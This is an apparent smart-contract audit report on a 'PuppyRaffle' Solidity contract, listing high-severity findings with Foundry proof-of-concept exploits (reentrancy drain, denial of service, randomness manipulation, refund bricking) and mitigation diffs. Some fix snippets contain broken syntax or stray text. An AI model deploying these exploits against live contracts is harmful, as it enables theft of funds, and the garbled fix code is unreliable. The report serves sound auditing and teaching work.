/*//////////////////////////////////////////////////////////////
                            TEMPLATE
//////////////////////////////////////////////////////////////*/

### [S-#] TITLE (Root Cause + Impact)

**Description:**

**Impact:**

**Proof of Concept:**

**Recommended Mitigation:**

/*//////////////////////////////////////////////////////////////
                                FINDINGS
//////////////////////////////////////////////////////////////*/

### [H-1] `PuppyRaffle::refund(uint256)` transfers funds back to user before removing them from `PuppyRaffl:players` allowing an attacker to drain all the funds from `PuppyRaffle` via a reentrant attack

**Description:** `PuppyRaffle::refund(uint256)` doesn't follow the smart-contract standard workflow of checks, effects, interactions. It refunds a player (interaction) before removing them from `PuppyRaffle:players` and emitting the event (effects). This allows an attacker to 'reenter' the function for another refund by using a smart-contract as a player and implementing a `receive()` function. By recursively calling for a refund inside the `receive()` function the attacker can drain the entire balance of the `PuppyRaffle` contract.

```{.solidity language=solidity .numberLines startsFrom="96"}
function refund(uint256 playerIndex) public {
    address playerAddress = players[playerIndex];
    require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
    require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

>>  payable(msg.sender).sendValue(entranceFee);

>>  players[playerIndex] = address(0);
>>  emit RaffleRefunded(playerAddress);
}
```

**Impact:** All of the funds can be drained from the `PuppyRaffle` contract at anytime by an attacker.

**Proof of Concept:** See the attack in action by implementing the following contract and test

1. Create attacker contract (~/src/ReentrantAttacker.sol)
    ```
    // SPDX-LICENSE-IDENTIFIER: UNLICENSED

    pragma solidity ^0.7.6;

    import { PuppyRaffle } from './PuppyRaffle.sol';

    contract ReentrantAttacker {
        PuppyRaffle target;

        constructor(address _targetAddress) {
            target = PuppyRaffle(_targetAddress);
        }

        function becomePlayer() external {
            address[] memory attacker = new address[](1);
            attacker[0] = address(this);
            target.enterRaffle{value: 1e18}(attacker);
        }

        function fundAttacker() external payable {}

        function attack() external {
            uint256 index = target.getActivePlayerIndex(address(this));
            target.refund(index);
        }

        receive() external payable {
            if(address(target).balance > 0){
                uint256 index = target.getActivePlayerIndex(address(this));
                target.refund(index);
            }
        }
    }
    ```

2. Create a test to run the attack (~/test/TestReentrantAttack)
    ```
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";
    import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

    contract TestRentrantAttack is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address playerOne = address(1);
        address playerTwo = address(2);
        address playerThree = address(3);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        ReentrantAttacker reentrantAttacker;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );

            reentrantAttacker = new ReentrantAttacker(
                address(puppyRaffle)
            );
        }

        function test_reentrant_attack() public {
            // Set up raffle with 3 players (3 ETH)
            address[] memory players = new address[](3);
            players[0] = playerOne;
            players[1] = playerTwo;
            players[2] = playerThree;
            puppyRaffle.enterRaffle{value: entranceFee * 3}(players);
            assertEq(address(puppyRaffle).balance, entranceFee * 3);

            // Fund attacker contract (1 ETH)
            reentrantAttacker.fundAttacker{value: entranceFee}();
            assertEq(address(reentrantAttacker).balance, entranceFee);

            // Add contract as player in raffle (4 ETH in raffle)
            reentrantAttacker.becomePlayer();
            assertEq(address(puppyRaffle).balance, entranceFee * 4);

            // Attack raffle and assert that attacker drained raffle
            reentrantAttacker.attack();
            assertEq(address(puppyRaffle).balance, 0);
            assertEq(address(reentrantAttacker).balance, entranceFee * 4);
            }
    }
    ```

3. Run the test
    ```
    forge test -mt test_reentrant_attack
    ```



**Recommended Mitigation:** Refactor `PuppyRaffle::refund(uint256)` to remove player from `PuppyRaffle::players` and emit event before refunding their entrance fee.

```{.diff language=diff .numberLines startsFrom="96"}
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

+       players[playerIndex] = address(0);
+       emit RaffleRefunded(playerAddress);

        payable(msg.sender).sendValue(entranceFee);

-       players[playerIndex] = address(0);
-       emit RaffleRefunded(playerAddress);
    }
```

### [H-2] `PuppyRaffle::totalFees` is stored as a `uint64`; if the fees to be collected during a winner selection are greater than 2^64-1 wei (approximately 18.44 ETH) then the down casting from `uint256` to `uint64` in `PuppyRaffle::selectWinner()` will lose value and brick the `PuppyRaffle::withdrawFees()` functionality

**Description:** When type casting down from a `uint256` to a `uint64` any value above the `uint64` max (2^64 - 1) will be lost during the conversion. If the fees to be collected during winner selection are greater than 2^64 - 1 wei, any value over 2^64 - 1 wei will be lost in the conversion. This results in the contract's actual balance after distributing winnings being greater than `PuppyRaffle::totalFees` regardless of whether or not there are active players, so when `PuppyRaffle::withdrawFees()` is called it will revert every time because `address(this).balance == uint256(totalFees)` will never evaluate to true.

At 20% of the total amount collected, the total fees will cross the 2^64 - 1 threshold at approximately 92.2 ETH. If the raffle ever has 93+ players (assuming the 1 ETH entrance fee from the deploy script) the contract will no longer have fee withdraw functionality.

```{.solidity language=solidity .numberLines startsFrom="28"}
    // We do some storage packing to save gas
    address public feeAddress;
>>  uint64 public totalFees = 0;

    // mappings to keep track of token traits
    mapping(uint256 => uint256) public tokenIdToRarity;
```

```{.solidity language=solidity .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
>>      totalFees = totalFees + uint64(fee);

        ...
    }
```

```{.solidity language=solidity .numberLines startsFrom="157"}
    function withdrawFees() external {
>>      require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

NOTE: there is also an overflow issue with the `totalFees = totalFees + uint64(fee);' line. Implementing the recommended fix below for the down casting bug will will address this issue as well.

**Impact:** Fees withdraw will fail indefinitely if the fees to be collected during winner selection ever exceed 2^64 - 1 wei.

**Proof of Concept:** Create the following test file and run

1. Create test (~/test/TestDownCastAttack.t.sol)

    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";

    contract TestDownCastAttack is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 25e18;
        address player1 = address(1);
        address player2 = address(2);
        address player3 = address(3);
        address player4 = address(4);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_down_cast_attack() public {
            // Set up raffle with 4 players (100 ETH)
            address[] memory players = new address[](4);
            players[0] = player1;
            players[1] = player2;
            players[2] = player3;
            players[3] = player4;
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);
            assertEq(address(puppyRaffle).balance, 100e18);

            // Advance time past raffle duration and select winner
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();

            // Totalfees should be 20 ETH (20% of 100 ETH); assert total fees are less than expected
            uint256 totalFees = puppyRaffle.totalFees();
            uint256 expectedFees = (4 * entranceFee * 20) / 100;
            assertLt(totalFees, expectedFees);

            // Withdraw fees and assert that withdraws fail because
            // address(this).balance != uint256(totalFees)
            vm.expectRevert();
            puppyRaffle.withdrawFees();
        }

        function test_overflow() public {
            // Demonstrate uint64 overflow (max value is 2^64 - 1)
            uint64 currentFees = type(uint64).max;
            uint64 fees = 10;
            uint64 totalFees = currentFees + fees;

            console2.log('totalFees', uint256(totalFees));
            assertLt(uint256(totalFees), uint256(currentFees));
            assertLt(uint256(totalFees), uint256(fees));
        }
    }
    ```

2. Run the test
    ```
    forge test --mp TestDownCastAttack
    ```

**Recommended Mitigation:** Change `PuppyRaffle::totalFees` to a `uint256`

```{.diff language=diff .numberLines startsFrom="28"}
    // We do some storage packing to save gas
    address public feeAddress;
+   uint256 public totalFees = 0;
-   uint64 public totalFees = 0;
```

```{.diff language=diff .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
+       totalFees = totalFees + fee;
-       totalFees = totalFees + uint64(fee);

        ...
    }
```

```{.diff language=diff .numberLines startsFrom="157"}
    function withdrawFees() external {
+       require(address(this).balance == totalFees, "PuppyRaffle: There are currently players active!");
-       require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

NOTE: an optional recommendation for the overflow bug noted above would be to use a newer version of solidity (0.8.0+), or if both the solidity version and uint64 are hardlines, SafeMath from Open Zeppelin is a strong recommendation to prevent overflow.

### [H-3] `PuppyRaffle::enterRaffle(address[])` uses an unbounded `for` loop to enforce the 'duplicate entrants are not allowed' rule resulting in significantly different user gas fees and allowing for a DoS attack vector.

**Description:** Unbounded `for` loops get more and more expensive as the number of loop iterations grows. User 100 will pay significantly more gas to enter the raffle than user 10. At some point the maximum transaction gas limit will be hit and new calls to `PuppyRaffle::enterRaffle(address[])` will all revert denying service to new entrants.

Ethereum Mainnet per transaction gas limit is approximately 16.77M (EIP-7825)

```{.solidity language=solidity .numberLines startsFrom="79"}
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
        }

>>      // Check for duplicates
>>      for (uint256 i = 0; i < players.length - 1; i++) {
>>          for (uint256 j = i + 1; j < players.length; j++) {
>>              require(players[i] != players[j], "PuppyRaffle: Duplicate player");
>>          }
>>      }
        emit RaffleEnter(newPlayers);
    }
```

NOTE: this loop will also fail if there are 2 players that request a refund. It will fail on address(0) != address(0) as it loops through the players array.

**Impact:** Raffle fairness is questionable when user 100 pays significantly more for entry than user 10, and new entrants may be denied entry if gas fees reach the network maximum transaction limit.

An attacker could inflate the amount of users to keep others from entering; at the deploy script's entrance fee of 1 ETH this would be expensive but still possible. Deployments with lower fees increase the probability/ease of attack.

**Proof of Concept:** Create and run the following test file to see the gas cost difference and the DoS attack in action

1. Create test file (~/test/TestDoSAttack.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";
    import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

    contract TestDoSAttack is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 25e18;
        address player1 = address(1);
        address player2 = address(2);
        address player3 = address(3);
        address player4 = address(4);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_gas_costs() public {
            // Loop over 100 individual entrants and see gas cost difference between entrant 10 and 100
            for (uint256 i; i < 100; i++) {
                address[] memory players = new address[](1);
                players[0] = address(i);

                if(i == 10 || i == 99) {
                    uint256 gasStart = gasleft();

                    puppyRaffle.enterRaffle{ value: entranceFee }(players);

                    uint256 gasEnd = gasleft();
                    uint256 gasUsed = gasStart - gasEnd;

                    console2.log('Player ', i);
                    console2.log('Gas used:', gasUsed);
                } else {
                    puppyRaffle.enterRaffle{ value: entranceFee }(players);
                }
            }
        }

        function test_dos_attack() public {
            // Loop over 197 entrants
            // ETH tx gas limit is approx 16.77M; entrant 196's gas is approx 16.03M
            // Entrant 197 is denied entry because the gas cost is > tx gas limit
            for (uint256 i; i < 197; i++) {
                address[] memory players = new address[](1);
                players[0] = address(i);

                if(i == 195) {
                    uint256 gasStart = gasleft();

                    puppyRaffle.enterRaffle{ value: entranceFee }(players);

                    uint256 gasEnd = gasleft();
                    uint256 gasUsed = gasStart - gasEnd;

                    console2.log('Player ', i + 1);
                    console2.log('Gas used:', gasUsed);
                } else if(i == 196) {
                    vm.expectRevert();
                    puppyRaffle.enterRaffle{ value: entranceFee }(players);
                } else {
                    puppyRaffle.enterRaffle{ value: entranceFee }(players);
                }
            }
        }

        function test_double_refund_attack() public {
            // Setup raffle with 4 players
            address[] memory players = new address[](4);
            players[0] = address(1);
            players[1] = address(2);
            players[2] = address(3);
            players[3] = address(4);
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

            // Refund first 2 players
            vm.prank(players[0]);
            puppyRaffle.refund(0);
            assertEq(puppyRaffle.players(0), address(0));

            vm.prank(players[1]);
            puppyRaffle.refund(1);
            assertEq(puppyRaffle.players(1), address(0));

            // Verify adding a legit new player fails
            address[] memory newPlayer = new address[](1);
            players[0] = address(5);

            vm.expectRevert("PuppyRaffle: Duplicate player");
            puppyRaffle.enterRaffle{ value: entranceFee }(newPlayer);
        }
    }
    ```
2. Run the tests
    ```
    forge test --mp TestDoSAttack.t.sol -vv
    ```

**NOTE** if the test fails try adding the following to foundry.toml to enforce the per tx gas limit:
```{.solidity language=solidity}
[profile.default]
# Sets the block gas limit for tests and scripts.
# To enforce the EIP-7825 per-transaction cap, set this to 16777216.
gas_limit = 16777216
```

**Recommended Mitigation:**
1. Consider not preventing duplicate addresses. A user can create any number of addresses to enter themselves multiple times anyways, so preventing duplicate addresses doesn't prevent a user from multiple entries.
2. Use a mapping to prevent duplicate addresses during raffle entry
    ```{.diff language=diff .numberLines startsFrom="23"}
        address[] public players;
    +   uint256 public raffleId = 1;
    +   mapping(address -> uint256) public addressToRaffleId;
        uint256 public raffleDuration;
        uint256 public raffleStartTime;
        address public previousWinner;
    ```
    ```{.diff language=diff .numberLines startsFrom="79"}
        function enterRaffle(address[] memory newPlayers) public payable {
            require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
            for (uint256 i = 0; i < newPlayers.length; i++) {
    +           require(addressToRaffleId[newPlayers[i]] != raffleId, "PuppyRaffle: Duplicate player");
                players.push(newPlayers[i]);
    +           addressToRaffleId[newPlayers[i]] = raffleId;
            }

    -       // Check for duplicates
    -       for (uint256 i = 0; i < players.length - 1; i++) {
    -           for (uint256 j = i + 1; j < players.length; j++) {
    -               require(players[i] != players[j], "PuppyRaffle: Duplicate player");
    -           }
    -       }
            emit RaffleEnter(newPlayers);
        }
    ```

    Refactor `PuppyRaffle::selectWinner()` for mapping
    ```{.diff language=diff .numberLines startsFrom="125"}
        function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
    +   raffleId++;
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
    ```

### [H-4] `PuppyRaffle::selectWinner()` tries to select a winner by generating randomness using on-chain data which can be manipulated to generate favorable results for an attacker.

**Description:** When selecting a random winner `PuppyRaffle::selectWinner()` uses a hash of the `msg.sender`, `block.timestamp`, and `block.difficulty/prevrandao` to generate a 'random' number for determining the index of the raffle winner. Attackers have several ways to attack and exploit this way of generating randomness. E.g. a node can delay transaction execution to manipulate block.timestamp, an attacker can predict the difficulty/prevrandao 'to a limited extent' ([EIP-4399](https://eips.ethereum.org/EIPS/eip-4399#predictability)), or an attacker can generate addresses until they get a favorable result.

```{.solidity language=solidity .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
        require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
>>      uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
        uint256 totalAmountCollected = players.length * entranceFee;
        ...
    }
```

**Impact:** The raffle winner selection can be manipulated to favor an attacker or too request refund when they know they are not the winner.

**Proof of Concept:** Create the following test file and run the tests.

1. Create test (~/test/TestWeakRandomnessAttacks.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";

    contract TestWeakRandomnessAttacks is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address playerOne = address(1);
        address playerTwo = address(2);
        address playerThree = address(3);
        address playerFour = address(4);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_select_winner_1() public {
            // Set up raffle for winner selection (4 players & duration passed)
            address[] memory players = new address[](4);
            players[0] = playerOne;
            players[1] = playerTwo;
            players[2] = playerThree;
            players[3] = playerFour;
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            // Loop through addresses until the desired winner's index is found
            // Then submit transaction to select winner using that address
            bool isWinner = false;
            for(uint256 i = 0; isWinner == false; i++) {
                uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                console2.log('Index', winnerIndex);
                if(winnerIndex == 0) {
                    vm.prank(address(i));
                    puppyRaffle.selectWinner();
                    isWinner = true;
                }
            }

            // Validate our desired winning address has been saved as the 'previousWinner'
            assertEq(puppyRaffle.previousWinner(), address(1));
        }

        function test_select_winner_2() public {
            address[] memory players = new address[](4);
            players[0] = playerOne;
            players[1] = playerTwo;
            players[2] = playerThree;
            players[3] = playerFour;
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            bool isWinner = false;
            for(uint256 i = 0; isWinner == false; i++) {
                uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                console2.log('Index', winnerIndex);
                if(winnerIndex == 1) {
                    vm.prank(address(i));
                    puppyRaffle.selectWinner();
                    isWinner = true;
                }
            }

            assertEq(puppyRaffle.previousWinner(), address(2));
        }

        function test_select_winner_3() public {
            address[] memory players = new address[](4);
            players[0] = playerOne;
            players[1] = playerTwo;
            players[2] = playerThree;
            players[3] = playerFour;
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            bool isWinner = false;
            for(uint256 i = 0; isWinner == false; i++) {
                uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                console2.log('Index', winnerIndex);
                if(winnerIndex == 2) {
                    vm.prank(address(i));
                    puppyRaffle.selectWinner();
                    isWinner = true;
                }
            }

            assertEq(puppyRaffle.previousWinner(), address(3));
        }

        function test_select_winner_4() public {
            address[] memory players = new address[](4);
            players[0] = playerOne;
            players[1] = playerTwo;
            players[2] = playerThree;
            players[3] = playerFour;
            puppyRaffle.enterRaffle{value: entranceFee * 4}(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            bool isWinner = false;
            for(uint256 i = 0; isWinner == false; i++) {
                uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                console2.log('Index', winnerIndex);
                if(winnerIndex == 3) {
                    vm.prank(address(i));
                    puppyRaffle.selectWinner();
                    isWinner = true;
                }
            }

            assertEq(puppyRaffle.previousWinner(), address(4));
        }
    }
    ```

2. Run the tests
   ```
   forge test --mp TestWeakRandomnessAttacks.t.sol -vv
   ```

**Recommended Mitigation:** Use Chainlink's VRF or some other third-party/off-chain randomness generator

- [Chainlink VRF](https://docs.chain.link/vrf)
- [Pyth Entropy](https://docs.pyth.network/entropy)

### [H-5] `PuppyRaffle::selectWinner()` uses players.length to determine the amount of fees collected and if there are enough players to close the raffle; an attacker can brick the contract with refunds and raffles can be completed with less than the required 4 players.

**Description:** `PuppyRaffle` doesn't track active players or collected fees independently; it uses players.length. When a player requests a refund players.length doesn't change, so the actual active players and fees collected for winnings calculations can drift. E.g. if 4 players enter and then 1 requests a refund, the contract will still act as if there are 4 active players and a balance of 4 entrance fees when there are only 3. At best the winner selection will revert (a balance of 3 ETH when the contract expects 4 will revert for a lack of funds); at worst an attacker can brick the contract by entering and requesting refunds enough times that the contract tries sending more ETH than it has preventing winner selection.

```{.solidity language=solidity .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
>>      require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length;
        address winner = players[winnerIndex];
>>      uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee);

        ...
    }
```

**Impact:** An attacker can prevent winner selection by growing the players array to the point where the calculated `prizePool` is more than the contract's balance.

**Proof of Concept:** Create and run the following test to see both issues

1. Create new test file (~/test/TestPlayersLengthAttack.t.sol)
    ```{.solidity language=solidity}
    // SPDX-License-Identifier: MIT

    pragma solidity ^0.7.6;
    pragma experimental ABIEncoderV2;

    import {Test, console2} from "forge-std/Test.sol";
    import {PuppyRaffle} from "../src/PuppyRaffle.sol";
    import {ReentrantAttacker} from "../src/ReentrantAttacker.sol";

    contract TestPlayersLengthAttack is Test {
        PuppyRaffle puppyRaffle;
        uint256 entranceFee = 1e18;
        address player1 = address(1);
        address player2 = address(2);
        address player3 = address(3);
        address player4 = address(4);
        address feeAddress = address(99);
        uint256 duration = 1 days;

        function setUp() public {
            puppyRaffle = new PuppyRaffle(
                entranceFee,
                feeAddress,
                duration
            );
        }

        function test_raffle_completion_attack(uint256 previousRaffleCompletions, uint256 activePlayers) public {
            // Set bounds for players and completed raffles to avoid network limitations like max tx gas limit
            previousRaffleCompletions = bound(previousRaffleCompletions, 0, 10);
            activePlayers = bound(activePlayers, 4, 156);

            // uint256 previousRaffleCompletions = 4;
            // uint256 activePlayers = 4;

            address[] memory players = new address[](4);
            players[0] = player1;
            players[1] = player2;
            players[2] = player3;
            players[3] = player4;

            // Run X amount of raffles (generate random protocol fee amounts attacker needs to account for)
            for(uint256 i; i < previousRaffleCompletions; i++) {
                puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);
                vm.warp(block.timestamp + duration + 1);
                vm.roll(block.number + 1);
                puppyRaffle.selectWinner();
            }

            /* Attack contract by determining how long players.length needs to be to cause a revert
            for lack of funds and entering/requesting refunds until lenth reaches target */
            // Setup raffle with random amount of active players
            address[] memory currentPlayers = new address[](activePlayers);
            for(uint256 i; i < activePlayers; i++) {
                currentPlayers[i] = address(i + 1);
            }
            puppyRaffle.enterRaffle{ value: entranceFee * activePlayers }(currentPlayers);

            uint256 payablePlayers = (address(puppyRaffle).balance * 100) / entranceFee;
            uint256 playersLengthNeeded = (payablePlayers / 80) + 1;

            // Get players array length the long way
            address attacker = address(200);
            vm.deal(attacker, 100 ether);
            address[] memory attackerEntry = new address[](1);
            attackerEntry[0] = attacker;

            vm.startPrank(attacker);
            puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
            uint256 playersLength = puppyRaffle.getActivePlayerIndex(attacker) + 1;
            puppyRaffle.refund(playersLength - 1);
            vm.stopPrank();


            // Enter enough times to push players.length to the required size
            for(uint256 i = playersLength; i < playersLengthNeeded; i++) {
                address attacker = address(200 + i);
                vm.deal(attacker, 100 ether);
                address[] memory attackerEntry = new address[](1);
                attackerEntry[0] = attacker;

                vm.prank(attacker);
                puppyRaffle.enterRaffle{ value: entranceFee }(attackerEntry);
            }

            // Request refunds for all attacker entries
            for(uint i = playersLength; i < playersLengthNeeded; i++) {
                address attacker = address(200 + i);
                vm.deal(attacker, 1 ether);
                address[] memory attackerEntry = new address[](1);
                attackerEntry[0] = attacker;

                uint256 index = puppyRaffle.getActivePlayerIndex(attacker);
                vm.prank(attacker);
                puppyRaffle.refund(index);
            }

            // Verify raffle completion fails
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            vm.expectRevert("PuppyRaffle: Failed to send prize pool to winner");
            puppyRaffle.selectWinner();
        }

        function test_less_than_four_players_raffle_completion() public {
            // Complete first raffle with 4 players
            address[] memory players = new address[](4);
            players[0] = player1;
            players[1] = player2;
            players[2] = player3;
            players[3] = player4;
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);
            puppyRaffle.selectWinner();

            // Now that we have extra balance because of the 20% protocol fees from the first raffle
            // the second raffle can be completed with only 3 active players
            puppyRaffle.enterRaffle{ value: entranceFee * 4 }(players);

            // Refund a user
            vm.prank(address(1));
            puppyRaffle.refund(0);

            // Manipulate winner selection so address(0) isn't the selected winner
            vm.warp(block.timestamp + duration + 1);
            vm.roll(block.number + 1);

            bool isValidWinner = false;
            uint256 addressNum;
            for(uint256 i = 0; isValidWinner == false; i++) {
                uint256 winnerIndex = uint256(keccak256(abi.encodePacked(address(i), block.timestamp, block.difficulty))) % players.length;
                if(winnerIndex > 0 && winnerIndex <= 3) {
                    console2.log('winning index: ', winnerIndex);
                    console2.log('winning address: ', players[winnerIndex]);

                    addressNum = i;
                    isValidWinner = true;
                }
            }

            // Finish raffle with only 3 active users
            vm.prank(address(addressNum));
            puppyRaffle.selectWinner();
        }
    }
    ```
2. Run the tests
    ```
    forge test --mp TestPlayersLengthAttack.t.sol
    ```

**Recommended Mitigation:** Track active players independently
```{.diff language=diff .numberLines startsFrom="23"}
    address[] public players;
+   uint256 activePlayers;
    uint256 public raffleDuration;
```

```{.diff language=diff .numberLines startsFrom="79"}
    function enterRaffle(address[] memory newPlayers) public payable {
        require(msg.value == entranceFee * newPlayers.length, "PuppyRaffle: Must send enough to enter raffle");
+       activePlayers += newPlayers.length;
        for (uint256 i = 0; i < newPlayers.length; i++) {
            players.push(newPlayers[i]);
        }

        ...
    }
```

Refund function **after** H-1 fix
```{.diff language=diff .numberLines startsFrom="96"}
    function refund(uint256 playerIndex) public {
        address playerAddress = players[playerIndex];
        require(playerAddress == msg.sender, "PuppyRaffle: Only the player can refund");
        require(playerAddress != address(0), "PuppyRaffle: Player already refunded, or is not active");

        players[playerIndex] = address(0);
+       activePlayers--;

        payable(msg.sender).sendValue(entranceFee);

        emit RaffleRefunded(playerAddress);
    }
```

```{.diff language=diff .numberLines startsFrom="125"}
    function selectWinner() external {
        require(block.timestamp >= raffleStartTime + raffleDuration, "PuppyRaffle: Raffle not over");
+       require(activePlayers >= 4, "PuppyRaffle: Need at least 4 players");
-       require(players.length >= 4, "PuppyRaffle: Need at least 4 players");
        uint256 winnerIndex =
            uint256(keccak256(abi.encodePacked(msg.sender, block.timestamp, block.difficulty))) % players.length
        address winner = players[winnerIndex];
+       uint256 totalAmountCollected = activePlayers * entranceFee;
-       uint256 totalAmountCollected = players.length * entranceFee;
        uint256 prizePool = (totalAmountCollected * 80) / 100;
        uint256 fee = (totalAmountCollected * 20) / 100;
        totalFees = totalFees + uint64(fee); digits for any value over 2^64 (18.44ish ETH)

        uint256 tokenId = totalSupply();

        // We use a different RNG calculate from the winnerIndex to determine rarity
        uint256 rarity = uint256(keccak256(abi.encodePacked(msg.sender, block.difficulty))) % 100;
        if (rarity <= COMMON_RARITY) {
            tokenIdToRarity[tokenId] = COMMON_RARITY;
        } else if (rarity <= COMMON_RARITY + RARE_RARITY) {
            tokenIdToRarity[tokenId] = RARE_RARITY;
        } else {
            tokenIdToRarity[tokenId] = LEGENDARY_RARITY;
        }

        delete players;
+       activePlayers = 0;
        raffleStartTime = block.timestamp;
        previousWinner = winner;
        (bool success,) = winner.call{value: prizePool}("");
        require(success, "PuppyRaffle: Failed to send prize pool to winner");
        _safeMint(winner, tokenId);
    }
```

Optional but recommended
```{.diff language=diff .numberLines startsFrom="157"}
    function withdrawFees() external {
+        require(activePlayers = 0, "PuppyRaffle: There are currently players active!");
-        require(address(this).balance == uint256(totalFees), "PuppyRaffle: There are currently players active!");
        uint256 feesToWithdraw = totalFees;
        totalFees = 0;
        (bool success,) = feeAddress.call{value: feesToWithdraw}("");
        require(success, "PuppyRaffle: Failed to withdraw fees");
    }
```

### [H-6] `PuppyRaffle::withdrawFees()` relies on a check against the contract's balance; an attacker can force a deposit via `selfdestruct()` bricking the withdraw functionality.

